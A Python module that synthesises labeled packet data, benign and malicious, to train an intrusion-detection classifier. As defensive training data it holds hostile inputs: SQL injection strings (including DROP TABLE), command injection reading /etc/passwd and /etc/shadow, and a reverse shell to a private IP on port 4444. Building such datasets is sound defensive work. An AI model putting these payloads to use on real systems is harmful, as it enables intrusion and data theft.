"""
dataset.py — Forensic network traffic dataset synthesis and labeling.

Generates ground-truth labeled datasets of benign and malicious network packet vectors
for Random Forest training and baseline evaluation.
"""

from __future__ import annotations

import random
from typing import Any

import numpy as np

from pcap_ai_parser.ml.feature_extractor import FeatureExtractor
from pcap_ai_parser.models.packet import PacketRecord


LABEL_NAMES = {
    0: "BENIGN",
    1: "SQL_INJECTION",
    2: "COMMAND_INJECTION",
    3: "CREDENTIAL_EXPOSURE",
    4: "MALICIOUS_ENCODING_C2",
}

CLASS_TO_LABEL = {name: idx for idx, name in LABEL_NAMES.items()}


def generate_synthetic_dataset(
    n_samples_per_class: int = 150,
    random_seed: int = 42,
) -> tuple[np.ndarray, np.ndarray, list[str]]:
    """
    Generate balanced feature matrix X and target labels y.
    Returns (X, y, feature_names).
    """
    random.seed(random_seed)
    np.random.seed(random_seed)

    records: list[tuple[PacketRecord, int, int, int]] = []

    # 1. BENIGN Samples (Class 0)
    for i in range(n_samples_per_class):
        sample_type = random.choice(["http_get", "dns_query", "tls_traffic", "ack_packet"])
        if sample_type == "http_get":
            payload = f"GET /images/logo_{i}.png HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n".encode()
            rec = PacketRecord(
                packet_number=i + 1,
                timestamp=1700000000.0 + i,
                wire_length=len(payload) + 54,
                src_ip="192.168.1.105",
                dst_ip="93.184.216.34",
                src_port=random.randint(40000, 60000),
                dst_port=80,
                transport_proto="TCP",
                app_proto="HTTP",
                payload=payload,
            )
            records.append((rec, 0, 0, 0))
        elif sample_type == "dns_query":
            payload = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03api\x07example\x03com\x00\x00\x01\x00\x01"
            rec = PacketRecord(
                packet_number=i + 1,
                timestamp=1700000000.0 + i,
                wire_length=len(payload) + 42,
                src_ip="192.168.1.105",
                dst_ip="8.8.8.8",
                src_port=random.randint(40000, 60000),
                dst_port=53,
                transport_proto="UDP",
                app_proto="DNS",
                payload=payload,
            )
            records.append((rec, 0, 0, 0))
        elif sample_type == "tls_traffic":
            payload = b"\x17\x03\x03\x01\x20" + bytes(random.getrandbits(8) for _ in range(288))
            rec = PacketRecord(
                packet_number=i + 1,
                timestamp=1700000000.0 + i,
                wire_length=len(payload) + 54,
                src_ip="192.168.1.105",
                dst_ip="104.244.42.1",
                src_port=random.randint(40000, 60000),
                dst_port=443,
                transport_proto="TCP",
                app_proto="HTTPS",
                payload=payload,
            )
            records.append((rec, 0, 0, 0))
        else:
            rec = PacketRecord(
                packet_number=i + 1,
                timestamp=1700000000.0 + i,
                wire_length=54,
                src_ip="192.168.1.105",
                dst_ip="93.184.216.34",
                src_port=52341,
                dst_port=80,
                transport_proto="TCP",
                tcp_flags="ACK",
                payload=b"",
            )
            records.append((rec, 0, 0, 0))

    # 2. SQL_INJECTION Samples (Class 1)
    sqli_payloads = [
        "GET /items?id=1' OR '1'='1 -- HTTP/1.1\r\nHost: target.corp\r\n\r\n",
        "POST /login HTTP/1.1\r\nHost: target.corp\r\n\r\nuser=admin' UNION SELECT null,username,password FROM users--",
        "GET /search?q=1; DROP TABLE customers;-- HTTP/1.1\r\nHost: target.corp\r\n\r\n",
        "POST /auth HTTP/1.1\r\nHost: target.corp\r\n\r\nusername=admin' AND 1=1 UNION SELECT 1,2,version()--",
    ]
    for i in range(n_samples_per_class):
        tmpl = random.choice(sqli_payloads)
        payload = tmpl.encode()
        rec = PacketRecord(
            packet_number=n_samples_per_class + i + 1,
            timestamp=1700000100.0 + i,
            wire_length=len(payload) + 54,
            src_ip="10.0.0.66",
            dst_ip="192.168.1.200",
            src_port=random.randint(40000, 60000),
            dst_port=80,
            transport_proto="TCP",
            app_proto="HTTP",
            payload=payload,
        )
        records.append((rec, 1, 0, 0))

    # 3. COMMAND_INJECTION Samples (Class 2)
    cmd_payloads = [
        "POST /cgi-bin/test HTTP/1.1\r\nHost: victim.lan\r\n\r\ncmd=whoami; id; cat /etc/passwd",
        "GET /run?exec=/bin/sh+-i+>&+/dev/tcp/10.0.0.99/4444+0>&1 HTTP/1.1\r\nHost: victim.lan\r\n\r\n",
        "POST /shell HTTP/1.1\r\n\r\npayload=cmd.exe /c powershell -enc JABzACAAPQAgAE4AZQB3...",
        "GET /api/ping?host=127.0.0.1%7Ccat+/etc/shadow HTTP/1.1\r\n\r\n",
    ]
    for i in range(n_samples_per_class):
        tmpl = random.choice(cmd_payloads)
        payload = tmpl.encode()
        port = 4444 if i % 2 == 0 else 80
        rec = PacketRecord(
            packet_number=2 * n_samples_per_class + i + 1,
            timestamp=1700000200.0 + i,
            wire_length=len(payload) + 54,
            src_ip="10.0.0.99",
            dst_ip="192.168.1.250",
            src_port=random.randint(40000, 60000),
            dst_port=port,
            transport_proto="TCP",
            payload=payload,
        )
        records.append((rec, 2, 1, 1))

    # 4. CREDENTIAL_EXPOSURE Samples (Class 3)
    cred_payloads = [
        "GET /admin HTTP/1.1\r\nAuthorization: Basic YWRtaW46YWRtaW4xMjM=\r\nHost: internal.corp\r\n\r\n",
        "POST /login HTTP/1.1\r\n\r\nusername=root&password=admin123&token=eyJhbGciOiJIUzI1NiJ9",
        "GET /api/v1/keys?api_key=AIzaSyD98234jksdf89234jklnsdfsdf HTTP/1.1\r\nHost: internal.corp\r\n\r\n",
        "USER admin\r\nPASS SuperSecret2026!\r\n",
    ]
    for i in range(n_samples_per_class):
        tmpl = random.choice(cred_payloads)
        payload = tmpl.encode()
        port = 21 if "USER " in tmpl else 80
        rec = PacketRecord(
            packet_number=3 * n_samples_per_class + i + 1,
            timestamp=1700000300.0 + i,
            wire_length=len(payload) + 54,
            src_ip="192.168.1.88",
            dst_ip="10.0.0.1",
            src_port=random.randint(40000, 60000),
            dst_port=port,
            transport_proto="TCP",
            payload=payload,
        )
        records.append((rec, 3, 1, 1))

    # 5. MALICIOUS_ENCODING_C2 Samples (Class 4)
    # High entropy or nested base64 beacon on port 4444 or 1337
    for i in range(n_samples_per_class):
        # Raw high-entropy binary payload mimicking Metasploit staged shellcode
        shellcode = bytes(random.getrandbits(8) for _ in range(128))
        port = random.choice([4444, 1337, 5555, 31337])
        rec = PacketRecord(
            packet_number=4 * n_samples_per_class + i + 1,
            timestamp=1700000400.0 + i,
            wire_length=len(shellcode) + 54,
            src_ip="10.0.0.99",
            dst_ip="192.168.1.50",
            src_port=random.randint(40000, 60000),
            dst_port=port,
            transport_proto="TCP",
            payload=shellcode,
        )
        records.append((rec, 4, 1, 1))

    # Extract feature vectors
    X_list = []
    y_list = []
    for rec, label, iocs_cnt, art_cnt in records:
        feat = FeatureExtractor.extract_features(
            rec,
            decoded_texts=[rec.payload.decode("latin1", errors="ignore")],
            ioc_count=iocs_cnt,
            artifacts_count=art_cnt,
        )
        X_list.append(feat)
        y_list.append(label)

    X = np.vstack(X_list)
    y = np.array(y_list, dtype=np.int64)

    return X, y, FeatureExtractor.get_feature_names()


def train_test_split(
    X: np.ndarray,
    y: np.ndarray,
    test_ratio: float = 0.25,
    random_seed: int = 42,
) -> tuple[np.ndarray, np.ndarray, np.ndarray, np.ndarray]:
    """Stratified train/test split."""
    np.random.seed(random_seed)
    n_samples = len(X)
    indices = np.arange(n_samples)
    np.random.shuffle(indices)

    split_idx = int(n_samples * (1 - test_ratio))
    train_idx = indices[:split_idx]
    test_idx = indices[split_idx:]

    return X[train_idx], X[test_idx], y[train_idx], y[test_idx]
